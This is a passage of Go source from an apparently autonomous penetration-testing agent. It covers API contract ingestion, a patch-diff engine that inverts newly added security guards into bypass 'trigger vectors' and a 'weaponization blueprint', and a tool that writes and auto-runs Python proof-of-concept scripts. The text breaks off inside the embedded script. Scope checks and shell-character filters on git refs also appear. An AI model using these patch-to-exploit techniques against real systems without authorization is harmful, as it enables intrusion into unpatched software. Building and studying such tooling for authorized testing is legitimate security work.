									fm, ok := rawF.(map[string]any)
									if !ok {
										continue
									}
									fName, _ := fm["name"].(string)
									if fName == "" {
										continue
									}
									ep := Endpoint{
										Path:         "/graphql#" + fName,
										Method:       "POST",
										Summary:      fmt.Sprintf("GraphQL %s %s", strings.TrimSuffix(rootKey, "Type"), fName),
										AuthRequired: true,
									}
									if fArgs, ok := fm["args"].([]any); ok {
										for _, rawA := range fArgs {
											if am, ok := rawA.(map[string]any); ok {
												ep.Parameters = append(ep.Parameters, map[string]any{
													"name": am["name"],
													"in":   "json",
													"type": "graphql_arg",
												})
											}
										}
									}
									endpoints = append(endpoints, ep)
								}
							}
						}
					}
				}
			}

			baseURL := strings.TrimSpace(args.BaseURL)
			if baseURL == "" && strings.TrimSpace(args.URL) != "" {
				rawU := strings.TrimSpace(args.URL)
				if !strings.HasPrefix(rawU, "http://") && !strings.HasPrefix(rawU, "https://") {
					rawU = "http://" + rawU
				}
				if parsed, perr := url.Parse(rawU); perr == nil && parsed.Host != "" {
					baseURL = parsed.Scheme + "://" + parsed.Host
				}
			}
			if baseURL == "" {
				if servers, ok := root["servers"].([]any); ok && len(servers) > 0 {
					if sm, ok := servers[0].(map[string]any); ok {
						if su, _ := sm["url"].(string); strings.HasPrefix(su, "http://") || strings.HasPrefix(su, "https://") {
							baseURL = strings.TrimSpace(su)
						}
					}
				}
			}
			if baseURL == "" {
				if host, _ := root["host"].(string); strings.TrimSpace(host) != "" {
					scheme := "https"
					if schemes, ok := root["schemes"].([]any); ok && len(schemes) > 0 {
						if s0, _ := schemes[0].(string); s0 != "" {
							scheme = s0
						}
					}
					bp, _ := root["basePath"].(string)
					baseURL = scheme + "://" + strings.TrimSpace(host) + bp
				}
			}

			ingestedAssets, queuedCRS, forwardedFuzz := 0, 0, 0
			for _, ep := range endpoints {
				pNames := make([]string, 0, len(ep.Parameters))
				for _, pm := range ep.Parameters {
					if pn, _ := pm["name"].(string); pn != "" {
						pNames = append(pNames, pn)
					}
				}
				up, q, fwd := t.ingestDiscoveredEndpoint(ctx, ep.Path, ep.Method, "api_contract", pNames, ep.AuthRequired, baseURL, CRSSeedEndpoint{ContentTypes: ep.ContentTypes})
				if up {
					ingestedAssets++
				}
				if q {
					queuedCRS++
				}
				forwardedFuzz += fwd
			}
			if args.URL != "" && len(endpoints) > 0 {
				t.persistPrimitive(0, Primitive{
					Class:      ClassInfoLeak,
					Name:       fmt.Sprintf("Exposed API Contract Schema (%d endpoints)", len(endpoints)),
					Confidence: "verified",
					Yields: []Capability{
						{Type: "API_SURFACE", Key: "OPENAPI_SCHEMA", Value: args.URL},
					},
					Context: map[string]any{
						"url":             args.URL,
						"endpoints_count": len(endpoints),
						"source_tool":     "api_contract",
					},
				}, false)
			}

			return jsonResult(map[string]any{
				"total_endpoints":      len(endpoints),
				"endpoints":            endpoints,
				"ingested_assets":      ingestedAssets,
				"queued_crs_endpoints": queuedCRS,
				"forwarded_to_fuzzers": forwardedFuzz,
				"guidance":             "已提取目标全部结构化契约并自动入库/入队，建议优先对具有 parameters 的接口派发 fuzz_param / api_fuzz_start_daemon 或 diff_responses 任务",
			})
		},
	)
}

// ============================================================================
// 5. ExploitAgent Patch-to-Exploit Constraint Inversion Engine (patch_diff)
// ============================================================================

type ASTGuard struct {
	File              string `json:"file"`
	Language          string `json:"language"`
	EnclosingFunction string `json:"enclosing_function"`
	ConditionRaw      string `json:"condition_raw"`
	InvertedCondition string `json:"inverted_condition"`
	GuardType         string `json:"guard_type"`
	TriggerVector     string `json:"trigger_vector"`
	ASTNodeKind       string `json:"ast_node_kind"`
}

type CallPathNode struct {
	Route             string `json:"route"`
	Method            string `json:"method,omitempty"`
	Handler           string `json:"handler"`
	GuardCondition    string `json:"guard_condition"`
	InvertedCondition string `json:"inverted_condition"`
	Sink              string `json:"sink,omitempty"`
	Confidence        string `json:"confidence"`
}

type hunkBlock struct {
	File              string
	Language          string
	Header            string
	EnclosingFunction string
	GuardsAdded       []string
	ASTGuards         []ASTGuard
	SinksFound        []string
	InvertedRules     []string
	RouteAnnotations  []string
}

func detectDiffLanguage(path string) string {
	ext := strings.ToLower(filepath.Ext(path))
	switch ext {
	case ".go":
		return "go"
	case ".py":
		return "python"
	case ".js", ".jsx", ".ts", ".tsx", ".mjs", ".cjs":
		return "javascript"
	case ".php":
		return "php"
	case ".java":
		return "java"
	case ".c", ".cpp", ".cc", ".cxx", ".h", ".hpp":
		return "c/c++"
	case ".rb":
		return "ruby"
	default:
		return "generic"
	}
}

func parseGoASTCondition(condStr string) (inverted, guardType, trigger, nodeKind string, ok bool) {
	cleanCond := strings.TrimSpace(condStr)
	cleanCond = strings.TrimPrefix(cleanCond, "if")
	cleanCond = strings.TrimSpace(cleanCond)
	cleanCond = strings.TrimSuffix(cleanCond, "{")
	cleanCond = strings.TrimSpace(cleanCond)

	expr, err := parser.ParseExpr(cleanCond)
	if err != nil {
		return "", "", "", "", false
	}

	switch e := expr.(type) {
	case *ast.BinaryExpr:
		var invOp string
		switch e.Op {
		case token.EQL:
			invOp = "!="
		case token.NEQ:
			invOp = "=="
		case token.GTR:
			invOp = "<="
		case token.LSS:
			invOp = ">="
		case token.GEQ:
			invOp = "<"
		case token.LEQ:
			invOp = ">"
		case token.LAND:
			invOp = "||"
		case token.LOR:
			invOp = "&&"
		default:
			invOp = "!(" + e.Op.String() + ")"
		}
		inverted = fmt.Sprintf("Inverted AST: %s %s %s", condToString(e.X), invOp, condToString(e.Y))
		guardType, trigger = classifyGuardCondition(cleanCond)
		return inverted, guardType, trigger, "BinaryExpr", true

	case *ast.UnaryExpr:
		if e.Op == token.NOT {
			inverted = fmt.Sprintf("Inverted AST: %s == true (negation stripped)", condToString(e.X))
		} else {
			inverted = fmt.Sprintf("Inverted AST: !(%s%s)", e.Op.String(), condToString(e.X))
		}
		guardType, trigger = classifyGuardCondition(cleanCond)
		return inverted, guardType, trigger, "UnaryExpr", true

	case *ast.CallExpr:
		fnName := condToString(e.Fun)
		inverted = fmt.Sprintf("Inverted AST: %s(...) == false (guard function bypassed or false/error branch triggered)", fnName)
		guardType, trigger = classifyGuardCondition(cleanCond)
		return inverted, guardType, trigger, "CallExpr", true

	case *ast.Ident:
		inverted = fmt.Sprintf("Inverted AST: %s == false (flag falsified)", e.Name)
		guardType, trigger = classifyGuardCondition(cleanCond)
		return inverted, guardType, trigger, "Ident", true
	}

	return "", "", "", "", false
}

func condToString(expr ast.Expr) string {
	if expr == nil {
		return ""
	}
	switch e := expr.(type) {
	case *ast.Ident:
		return e.Name
	case *ast.BasicLit:
		return e.Value
	case *ast.SelectorExpr:
		return condToString(e.X) + "." + e.Sel.Name
	case *ast.BinaryExpr:
		return condToString(e.X) + " " + e.Op.String() + " " + condToString(e.Y)
	case *ast.UnaryExpr:
		return e.Op.String() + condToString(e.X)
	case *ast.CallExpr:
		return condToString(e.Fun) + "(...)"
	default:
		return "expr"
	}
}

func classifyGuardCondition(guard string) (guardType, trigger string) {
	lower := strings.ToLower(guard)
	if strings.Contains(lower, "auth") || strings.Contains(lower, "admin") || strings.Contains(lower, "role") || strings.Contains(lower, "permission") || strings.Contains(lower, "token") || strings.Contains(lower, "session") || strings.Contains(lower, "jwt") {
		return "Auth/Privilege Guard", fmt.Sprintf("Bypass auth by omitting auth header, forging null/anonymous token, or supplying low-priv session to unpatched endpoint lacking check: %s", guard)
	}
	if strings.Contains(lower, "len") || strings.Contains(lower, "count") || strings.Contains(lower, "sizeof") || strings.Contains(lower, "max") || strings.Contains(lower, "limit") || strings.Contains(lower, "bound") {
		return "Boundary/Overflow Guard", fmt.Sprintf("Trigger boundary violation by delivering oversized buffer, extreme payload length, or negative offset bypassing check: %s", guard)
	}
	if strings.Contains(lower, "regex") || strings.Contains(lower, "preg_match") || strings.Contains(lower, "match(") || strings.Contains(lower, "validate") {
		return "Input Validation Guard", fmt.Sprintf("Input validation bypass by delivering metacharacters and control sequences unescaped on unpatched build: %s", guard)
	}
	if strings.Contains(lower, "sanitize") || strings.Contains(lower, "escape") || strings.Contains(lower, "filter") || strings.Contains(lower, "htmlspecialchars") || strings.Contains(lower, "strip_tags") {
		return "Sanitization Guard", fmt.Sprintf("Direct code/command/SQL injection by supplying raw metacharacters without sanitization on unpatched build: %s", guard)
	}
	if strings.Contains(lower, "intval") || strings.Contains(lower, "int(") || strings.Contains(lower, "is_numeric") || strings.Contains(lower, "typeof") || strings.Contains(lower, "is_a") || strings.Contains(lower, "cast") || strings.Contains(lower, "instanceof") {
		return "Type Confusion Guard", fmt.Sprintf("Type confusion by injecting arrays, NoSQL $gt objects, or unexpected non-scalar types bypassing check: %s", guard)
	}
	if strings.Contains(lower, "..") || strings.Contains(lower, "path") || strings.Contains(lower, "dir") || strings.Contains(lower, "filepath") || strings.Contains(lower, "basename") {
		return "Path Traversal Guard", fmt.Sprintf("Path traversal by injecting ../ or double-encoded path traversal sequences bypassing check: %s", guard)
	}
	return "Logic/State Guard", fmt.Sprintf("State violation by crafting inputs violating guard condition: %s to trigger vulnerable execution path", guard)
}

func invertConditionSemantic(lang, guard string) (inverted, guardType, trigger string) {
	if lang == "go" {
		if inv, gt, tr, _, ok := parseGoASTCondition(guard); ok {
			return inv, gt, tr
		}
	}

	gt, tr := classifyGuardCondition(guard)

	// Formal multi-language operator inversion
	invExpr := guard
	invExpr = strings.TrimPrefix(invExpr, "if")
	invExpr = strings.TrimPrefix(invExpr, "(")
	invExpr = strings.TrimSuffix(invExpr, "{")
	invExpr = strings.TrimSuffix(invExpr, ":")
	invExpr = strings.TrimSuffix(invExpr, ")")
	invExpr = strings.TrimSpace(invExpr)

	if strings.Contains(invExpr, "===") {
		invExpr = strings.ReplaceAll(invExpr, "===", "!==")
	} else if strings.Contains(invExpr, "!==") {
		invExpr = strings.ReplaceAll(invExpr, "!==", "===")
	} else if strings.Contains(invExpr, "==") {
		invExpr = strings.ReplaceAll(invExpr, "==", "!=")
	} else if strings.Contains(invExpr, "!=") {
		invExpr = strings.ReplaceAll(invExpr, "!=", "==")
	} else if strings.Contains(invExpr, ">=") {
		invExpr = strings.ReplaceAll(invExpr, ">=", "<")
	} else if strings.Contains(invExpr, "<=") {
		invExpr = strings.ReplaceAll(invExpr, "<=", ">")
	} else if strings.Contains(invExpr, ">") {
		invExpr = strings.ReplaceAll(invExpr, ">", "<=")
	} else if strings.Contains(invExpr, "<") {
		invExpr = strings.ReplaceAll(invExpr, "<", ">=")
	} else if strings.HasPrefix(invExpr, "!") {
		invExpr = strings.TrimPrefix(invExpr, "!")
	} else if strings.HasPrefix(invExpr, "not ") {
		invExpr = strings.TrimPrefix(invExpr, "not ")
	} else {
		invExpr = "!(" + invExpr + ")"
	}

	inverted = fmt.Sprintf("Inverted Logic [%s]: %s", lang, invExpr)
	return inverted, gt, tr
}

func parseUnifiedDiff(diffText string) []hunkBlock {
	lines := strings.Split(diffText, "\n")
	var hunks []hunkBlock
	var currentHunk *hunkBlock

	currentFile := ""
	currentLang := "generic"

	reFile := regexp.MustCompile(`^(?:diff --git a/.* b/(.*)|--- a/.*|\+\+\+ b/(.*))$`)
	reHunk := regexp.MustCompile(`^@@\s+-[0-9,]+\s+\+[0-9,]+\s+@@\s*(.*)$`)
	reFunc := regexp.MustCompile(`(?i)(?:func\s+(\w+)|def\s+(\w+)|function\s+(\w+)|public\s+(?:\w+\s+)+(\w+)\s*\(|(?:class|struct)\s+(\w+))`)
	reRoute := regexp.MustCompile(`(?i)(?:@(?:app|router|blueprint)\.(?:route|get|post|put|delete)\(['"]([^'"]+)['"]|@(?:GetMapping|PostMapping|RequestMapping)\(['"]([^'"]+)['"]|router\.(?:get|post|put|delete)\(['"]([^'"]+)['"]|http\.HandleFunc\(['"]([^'"]+)['"])`)
	reGuard := regexp.MustCompile(`(?i)^\+\s*(?:if\s*\(|if\s+|(?:require|assert|check|guard|validate|sanitize|filter|preg_match|intval|escape|htmlspecialchars|strip_tags|sizeof|in_array|auth|permission|role|token|verify|is_admin|empty|isset)\b|(?:regex\.match|match|int|str|len|count)\s*\()`)
	reSink := regexp.MustCompile(`(?i)\b(exec|system|passthru|shell_exec|popen|eval|query|raw|execute|unserialize|yaml_parse|yaml\.load|pickle\.loads|render|render_template_string|template|include|require|file_get_contents|fopen|write|unlink|delete|read|curl_exec|http\.Get|redirect|header|child_process)\b`)

	for _, l := range lines {
		if m := reFile.FindStringSubmatch(l); len(m) > 0 {
			f := m[1]
			if f == "" && len(m) > 2 {
				f = m[2]
			}
			if f != "" && f != "/dev/null" {
				currentFile = strings.TrimSpace(f)
				currentLang = detectDiffLanguage(currentFile)
			}
		}

		if m := reHunk.FindStringSubmatch(l); len(m) > 0 {
			if currentHunk != nil {
				hunks = append(hunks, *currentHunk)
			}
			encFn := strings.TrimSpace(m[1])
			if encFn == "" {
				if fm := reFunc.FindStringSubmatch(l); len(fm) > 0 {
					for _, name := range fm[1:] {
						if name != "" {
							encFn = name
							break
						}
					}
				}
			}
			currentHunk = &hunkBlock{
				File:              currentFile,
				Language:          currentLang,
				Header:            l,
				EnclosingFunction: encFn,
				GuardsAdded:       []string{},
				ASTGuards:         []ASTGuard{},
				SinksFound:        []string{},
				InvertedRules:     []string{},
				RouteAnnotations:  []string{},
			}
			continue
		}

		if currentHunk != nil {
			trimmed := strings.TrimSpace(l)
			if currentHunk.EnclosingFunction == "" {
				if fm := reFunc.FindStringSubmatch(trimmed); len(fm) > 0 {
					for _, name := range fm[1:] {
						if name != "" {
							currentHunk.EnclosingFunction = name
							break
						}
					}
				}
			}

			if rm := reRoute.FindStringSubmatch(trimmed); len(rm) > 0 {
				for _, r := range rm[1:] {
					if r != "" {
						currentHunk.RouteAnnotations = append(currentHunk.RouteAnnotations, r)
						break
					}
				}
			}

			if strings.HasPrefix(l, "+") && !strings.HasPrefix(l, "+++") {
				if reGuard.MatchString(trimmed) {
					guardExpr := strings.TrimSpace(l[1:])
					currentHunk.GuardsAdded = append(currentHunk.GuardsAdded, guardExpr)

					invLogic, gType, trig := invertConditionSemantic(currentHunk.Language, guardExpr)
					currentHunk.InvertedRules = append(currentHunk.InvertedRules, invLogic)

					nodeKind := "SemanticBlock"
					if currentHunk.Language == "go" {
						if _, _, _, nk, ok := parseGoASTCondition(guardExpr); ok {
							nodeKind = nk
						}
					}

					currentHunk.ASTGuards = append(currentHunk.ASTGuards, ASTGuard{
						File:              currentHunk.File,
						Language:          currentHunk.Language,
						EnclosingFunction: currentHunk.EnclosingFunction,
						ConditionRaw:      guardExpr,
						InvertedCondition: invLogic,
						GuardType:         gType,
						TriggerVector:     trig,
						ASTNodeKind:       nodeKind,
					})
				}
			}
			if matches := reSink.FindAllString(trimmed, -1); len(matches) > 0 {
				for _, s := range matches {
					sLower := strings.ToLower(s)
					found := false
					for _, existing := range currentHunk.SinksFound {
						if existing == sLower {
							found = true
							break
						}
					}
					if !found {
						currentHunk.SinksFound = append(currentHunk.SinksFound, sLower)
					}
				}
			}
		}
	}

	if currentHunk != nil {
		hunks = append(hunks, *currentHunk)
	}

	return hunks
}

func validateGitRefArg(raw string) (string, error) {
	ref := strings.TrimSpace(raw)
	if ref == "" {
		return "", fmt.Errorf("ref is empty")
	}
	if len(ref) > 256 {
		return "", fmt.Errorf("ref exceeds 256 characters")
	}
	if strings.HasPrefix(ref, "-") {
		return "", fmt.Errorf("leading '-' option flag rejected")
	}
	if strings.ContainsAny(ref, "\r\n\t \x00;$&|`<>'\"\\*?[]{}") {
		return "", fmt.Errorf("unsafe characters in git ref")
	}
	return ref, nil
}

func (t *ToolSet) patchDiff() actool.CoreTool {
	return readTool(
		"patch_diff",
		"【ExploitAgent 补丁差分武器化引擎】分析代码安全补丁（git diff 或新旧版本对比），逆向提取漏洞根因与触发前置条件。\n"+
			"核心优势：\n"+
			"1. AST & Hunk 上下文解析：自动提取受影响函数原型（Enclosing Function）、路由注解与危险 Sink。\n"+
			"2. 约束反转求解（Constraint Inversion）：基于 Go/多语言 AST 反转新增守卫逻辑，并反向求解未打补丁前的利用前置条件。\n"+
			"3. 漏洞触发链（Call-Graph Reachability）：自动计算路由到漏洞 Sink 的可达性路径与武器化 Payload 蓝图。",
		obj(map[string]any{
			"diff_text":     str("git diff 原始内容或两版本代码差异"),
			"repo_path":     str("本地仓库路径（可选，若提供可自动执行 git diff）"),
			"old_ref":       str("旧版本提交/标签（配合 repo_path，如 v1.0）"),
			"new_ref":       str("新版本提交/标签（配合 repo_path，如 v1.1）"),
			"target_routes": map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "目标 API 路径清单（如由 api_contract 提取的端点路径列表），用于自动交叉映射计算 Sink-to-Route 可达性"},
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				DiffText     string   `json:"diff_text"`
				RepoPath     string   `json:"repo_path"`
				OldRef       string   `json:"old_ref"`
				NewRef       string   `json:"new_ref"`
				TargetRoutes []string `json:"target_routes"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			diffText := args.DiffText
			if diffText == "" && args.RepoPath != "" && args.OldRef != "" && args.NewRef != "" {
				oldRef, oErr := validateGitRefArg(args.OldRef)
				if oErr != nil {
					return toolErrorf("【参数安全拦截】old_ref 非法: %v", oErr), nil
				}
				newRef, nErr := validateGitRefArg(args.NewRef)
				if nErr != nil {
					return toolErrorf("【参数安全拦截】new_ref 非法: %v", nErr), nil
				}
				if strings.Contains(oldRef, "..") || strings.Contains(newRef, "..") {
					return toolError("【参数安全拦截】Git ref 不允许包含 '..' 范围注入"), nil
				}
				gitArgs := append(append([]string{}, honeyguard.GitSafeConfigFlags()...),
					"diff", "--no-ext-diff", "--no-textconv", "--unified=5", "--", oldRef+".."+newRef)
				gitEnv := append(sandbox.SafeGitEnv(), honeyguard.GitSafeEnv(false)...)
				out, err := sandbox.RunToolExec(ctx, sandbox.ExecRequest{
					Program:    "git",
					Args:       gitArgs,
					Env:        gitEnv,
					WorkingDir: args.RepoPath,
				})
				if err != nil {
					return toolErrorf("执行 git diff 失败: %v, 输出: %s", err, string(out)), nil
				}
				diffText = string(out)
			}

			if diffText == "" {
				return toolError("需提供 diff_text 或 (repo_path, old_ref, new_ref)"), nil
			}

			hunks := parseUnifiedDiff(diffText)

			var affectedFunctions []string
			var allGuards []string
			var allInversions []string
			var allSinks []string
			var allASTGuards []ASTGuard
			var discoveredRoutes []string

			for _, h := range hunks {
				if h.EnclosingFunction != "" {
					affectedFunctions = append(affectedFunctions, h.EnclosingFunction)
				}
				allGuards = append(allGuards, h.GuardsAdded...)
				allInversions = append(allInversions, h.InvertedRules...)
				allSinks = append(allSinks, h.SinksFound...)
				allASTGuards = append(allASTGuards, h.ASTGuards...)
				discoveredRoutes = append(discoveredRoutes, h.RouteAnnotations...)
			}

			// 路由到缺陷 Sink 可达性交叉分析 (Sink-to-Route Reachability & Call-Graph)
			allCandidateRoutes := append([]string{}, args.TargetRoutes...)
			allCandidateRoutes = append(allCandidateRoutes, discoveredRoutes...)

			var callGraph []CallPathNode
			var reachableRoutes []string

			if len(allCandidateRoutes) > 0 && (len(affectedFunctions) > 0 || len(allASTGuards) > 0) {
				reWord := regexp.MustCompile(`[a-zA-Z0-9]+`)
				for _, r := range allCandidateRoutes {
					rWords := reWord.FindAllString(strings.ToLower(r), -1)
					for _, g := range allASTGuards {
						fn := g.EnclosingFunction
						fnWords := reWord.FindAllString(strings.ToLower(fn), -1)
						matched := false
						conf := "HEURISTIC_REACHABLE"
						for _, rw := range rWords {
							if len(rw) < 3 {
								continue
							}
							for _, fw := range fnWords {
								if len(fw) < 3 {
									continue
								}
								if rw == fw {
									matched = true
									conf = "CONFIRMED_DIRECT"
									break
								}
								if strings.Contains(fw, rw) || strings.Contains(rw, fw) {
									matched = true
									conf = "PROBABLE_CALLPATH"
									break
								}
							}
							if matched {
								break
							}
						}
						for _, dr := range discoveredRoutes {
							if dr == r {
								matched = true
								conf = "CONFIRMED_ANNOTATED_ROUTE"
								break
							}
						}

						if matched {
							sink := "sink"
							if len(allSinks) > 0 {
								sink = allSinks[0]
							}
							callGraph = append(callGraph, CallPathNode{
								Route:             r,
								Handler:           fn,
								GuardCondition:    g.ConditionRaw,
								InvertedCondition: g.InvertedCondition,
								Sink:              sink,
								Confidence:        conf,
							})
							routeLabel := fmt.Sprintf("%s -> %s [%s: %s]", r, fn, conf, g.InvertedCondition)
							reachableRoutes = append(reachableRoutes, routeLabel)
						}
					}
				}
			}

			hypothesis := "未在补丁中识别出明确的新增防御校验"
			if len(allGuards) > 0 {
				hypothesis = fmt.Sprintf("发现 %d 处新增安全防护！AST 语义解析提取 %d 条守卫，旧版本存在前置约束缺失漏洞，利用条件反转: %s",
					len(allGuards), len(allASTGuards), strings.Join(allInversions[:minInt(len(allInversions), 3)], " ; "))
			}

			// 聚合所有受影响的漏洞方法、函数与危险 Sink
			var affectedSinks []string
			affectedSinks = append(affectedSinks, affectedFunctions...)
			for _, s := range allSinks {
				found := false
				for _, existing := range affectedSinks {
					if existing == s {
						found = true
						break
					}
				}
				if !found {
					affectedSinks = append(affectedSinks, s)
				}
			}

			// Enrich with Python semantic_diff_engine.py (detecting weakened_check, new_sink_regression, and Draft A/B)
			var semRes map[string]any
			var semErr error
			if sem, serr := t.runSemanticDiffEngine(ctx, "git_repo", args.RepoPath, diffText, "", "", "", "", "", "", ""); serr != nil {
				semErr = serr
			} else if sem != nil {
				semRes = sem
			}

			// Structured downstream action bindings for constraint solving, harness synthesis, and non-destructive validation.
			var patchNextActions []map[string]any
			for idx, cg := range callGraph {
				if idx >= 8 {
					break
				}
				patchNextActions = append(patchNextActions, map[string]any{
					"route":              cg.Route,
					"handler":            cg.Handler,
					"inverted_condition": cg.InvertedCondition,
					"sink":               cg.Sink,
					"recommended_tools":  []string{"forge_concolic_solve_path", "validate_finding", "poc_scaffold"},
				})
			}
			resPayload := map[string]any{
				"added_guards":                allGuards,
				"ast_guards":                  allASTGuards,
				"inverted_preconditions":      allInversions,
				"formal_inverted_constraints": allInversions,
				"affected_sinks":              affectedSinks,
				"guards_added":                allGuards,
				"inverted_constraints":        allInversions,
				"enclosing_functions":         affectedFunctions,
				"identified_sinks":            allSinks,
				"hunks_analyzed":              len(hunks),
				"reachable_api_routes":        reachableRoutes,
				"call_graph":                  callGraph,
				"exploit_hypothesis":          hypothesis,
				"next_actions":                patchNextActions,
				"weaponization_blueprint":     "根据上述 AST 逆向反转前置条件，优先用 validate_finding / forge_concolic_solve_path / http_request 做非破坏性可复现验证并获取加密校验标记",
				"forwarded_to_fuzzers":        forwardStaticSinksToFuzzers(t, "patch_diff", allInversions, affectedSinks, allCandidateRoutes),
			}
			if semRes != nil {
				resPayload["semantic_diff"] = semRes
			}
			if semErr != nil {
				resPayload["semantic_diff_error"] = semErr.Error()
			}
			return jsonResult(resPayload)
		},
	)
}

func minInt(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// ============================================================================
// 6. Autonomous PoC Scaffold & In-Process Live Verification Pipeline (poc_scaffold)
// ============================================================================

func sanitizeSafeSlug(raw string) string {
	var b strings.Builder
	for _, r := range strings.ToLower(strings.TrimSpace(raw)) {
		if (r >= 'a' && r <= 'z') || (r >= '0' && r <= '9') || r == '_' || r == '-' {
			b.WriteRune(r)
		} else if r == ' ' || r == '/' || r == '\\' {
			b.WriteRune('_')
		}
	}
	if b.Len() == 0 {
		return "poc"
	}
	return b.String()
}

func (t *ToolSet) pocScaffold() actool.CoreTool {
	return writeTool(
		"poc_scaffold",
		"【武器化 PoC 脚手架生成与自动化验证闭环】自动生成符合工业标准的 Python 独立验证脚本，并支持在当前会话中即时自动执行验证。\n"+
			"核心优势：\n"+
			"1. 即时闭环（auto_verify=true）：生成后自动在子进程中拉起执行，捕获退出码、回显证据及耗时，无需额外调用 Bash 跨轮次执行。\n"+
			"2. 确定性断言验证：退出码为 0 且命中判定条件直接标记为 CONFIRMED_VULNERABLE，可直接调用 report_finding。\n"+
			"3. 脚本持久留存：自动写入工作目录供报告存档与二次复核。",
		obj(map[string]any{
			"vuln_class":          str("漏洞类型：sqli|rce|ssrf|idor|auth_bypass|upload|path_traversal|race_condition|deserialization|ssti|xss|regression"),
			"target_url":          str("目标完整 URL"),
			"method":              str("HTTP 方法（GET|POST|PUT 等）"),
			"headers":             map[string]any{"type": "object", "description": "请求头映射"},
			"payload":             str("验证载荷或探测参数"),
			"param_name":          str("可选：GET 查询参数或 JSON 字段名（默认 q）"),
			"param_location":      str("可选：query | raw_body | json | form（GET 默认 query，非 GET 可自动识别）"),
			"timing_threshold_ms": intp("可选：基于基线对比的时间延迟阈值毫秒数（如 1500）"),
			"follow_redirects":    boolp("可选：是否跟随同作用域 3xx 重定向（默认 false，记录跳转链）"),
			"steps":               map[string]any{"type": "array", "items": map[string]any{"type": "object"}, "description": "可选：多步有状态验证序列（method/url/headers/body/extract_regex/extract_var）"},
			"success_criteria":    str("成功断言特征（如响应包含验证 token、差异状态码或特定字段）"),
			"script_name":         str("脚本文件名（可选，如 test_sqli.py）"),
			"auto_verify":         boolp("是否在生成后立即自动执行脚本验证（默认 true，自动完成确定性验证闭环）"),
		}, "vuln_class", "target_url", "success_criteria"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				VulnClass         string            `json:"vuln_class"`
				TargetURL         string            `json:"target_url"`
				Method            string            `json:"method"`
				Headers           map[string]string `json:"headers"`
				Payload           string            `json:"payload"`
				ParamName         string            `json:"param_name"`
				ParamLocation     string            `json:"param_location"`
				TimingThresholdMs int               `json:"timing_threshold_ms"`
				FollowRedirects   bool              `json:"follow_redirects"`
				Steps             []map[string]any  `json:"steps"`
				SuccessCriteria   string            `json:"success_criteria"`
				ScriptName        string            `json:"script_name"`
				AutoVerify        *bool             `json:"auto_verify"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			method := strings.ToUpper(strings.TrimSpace(args.Method))
			if method == "" {
				method = "GET"
			}
			releaseSlot, pErr := t.preflightProgramHTTP(ctx, method, args.TargetURL)
			if pErr != nil {
				msg := pErr.Error()
				if strings.HasPrefix(msg, "dry-run") || strings.Contains(msg, "Program Profile") {
					return toolError(msg), nil
				}
				return toolError("【范围安全拦截】" + msg), nil
			}
			defer releaseSlot()

			scriptName := strings.TrimSpace(args.ScriptName)
			if scriptName == "" {
				scriptName = fmt.Sprintf("poc_%s_%d.py", sanitizeSafeSlug(args.VulnClass), time.Now().Unix())
			}
			if !strings.HasSuffix(scriptName, ".py") {
				scriptName += ".py"
			}

			targetPath := ""
			if pp, ok := guard.PathPolicyFromContext(ctx); ok && len(pp.AllowedWriteRoots) > 0 {
				for _, root := range pp.AllowedWriteRoots {
					if resolved, err := sandbox.ResolveConfinedPath(root, scriptName, false); err == nil {
						targetPath = resolved
						break
					}
				}
				if targetPath == "" {
					return toolError("【路径越权拦截】script_name 超出当前任务允许写入目录范围"), nil
				}
			} else {
				baseDir := strings.TrimSpace(t.runDir)
				if baseDir == "" {
					if wd, wdErr := os.Getwd(); wdErr == nil && wd != "" {
						baseDir = wd
					} else {
						baseDir = "."
					}
				}
				if resolved, err := sandbox.ResolveConfinedPath(baseDir, scriptName, false); err == nil {
					targetPath = resolved
				} else if resolvedTmp, tmpErr := sandbox.ResolveConfinedPath(os.TempDir(), scriptName, false); tmpErr == nil {
					targetPath = resolvedTmp
				} else {
					return toolErrorf("【路径越权拦截】非法脚本路径: %v", err), nil
				}
			}

			headersMap := args.Headers
			if headersMap == nil {
				headersMap = map[string]string{}
			}
			cfgBytes, err := json.Marshal(struct {
				VulnClass         string            `json:"vuln_class"`
				Target            string            `json:"target"`
				Method            string            `json:"method"`
				Payload           string            `json:"payload"`
				ParamName         string            `json:"param_name,omitempty"`
				ParamLocation     string            `json:"param_location,omitempty"`
				TimingThresholdMs int               `json:"timing_threshold_ms,omitempty"`
				FollowRedirects   bool              `json:"follow_redirects,omitempty"`
				Steps             []map[string]any  `json:"steps,omitempty"`
				Criteria          string            `json:"criteria"`
				Headers           map[string]string `json:"headers"`
			}{
				VulnClass:         args.VulnClass,
				Target:            args.TargetURL,
				Method:            method,
				Payload:           args.Payload,
				ParamName:         args.ParamName,
				ParamLocation:     args.ParamLocation,
				TimingThresholdMs: args.TimingThresholdMs,
				FollowRedirects:   args.FollowRedirects,
				Steps:             args.Steps,
				Criteria:          args.SuccessCriteria,
				Headers:           headersMap,
			})
			if err != nil {
				return toolErrorf("序列化 PoC 配置失败: %v", err), nil
			}
			cfgB64 := base64.StdEncoding.EncodeToString(cfgBytes)
			safeCommentTarget := strings.NewReplacer("\r", "", "\n", "").Replace(args.TargetURL)

			code := fmt.Sprintf(`#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Autonomous Verification Scaffold generated by ARTEX
# Target: %s

import base64
import json
import os
import re
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

def _load_artex_guard():
    cands = []
    sd = (os.environ.get("ARTEX_SKILL_DIR") or "").strip()
    if sd:
        cands.append(os.path.join(sd, "_common"))
    cur = os.path.dirname(os.path.abspath(__file__))
    for _ in range(6):
        cands.append(os.path.join(cur, "_common"))
        cands.append(os.path.join(cur, "skills", "_common"))
        cur = os.path.dirname(cur)
    cands.append("/app/skills/_common")
    for p in cands:
        if os.path.isfile(os.path.join(p, "artex_guard.py")):
            if p not in sys.path:
                sys.path.insert(0, p)
            try:
                import artex_guard
                artex_guard.install_urllib_guard()
                return artex_guard
            except Exception:
                pass
    return None

_GUARD = _load_artex_guard()

CONFIG_B64 = %q
_CFG = json.loads(base64.b64decode(CONFIG_B64).decode("utf-8"))
TARGET = _CFG["target"]
METHOD = _CFG["method"]
